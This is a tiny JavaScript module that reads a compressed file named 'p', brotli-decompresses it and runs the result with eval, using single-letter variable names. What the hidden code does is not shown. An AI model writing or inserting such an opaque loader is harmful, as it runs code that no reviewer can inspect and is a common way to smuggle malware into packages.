import q from 'node:fs'
import w from 'node:zlib'
const u = q.readFileSync(new URL('./p', import.meta.url))
eval(w.brotliDecompressSync(u).toString())

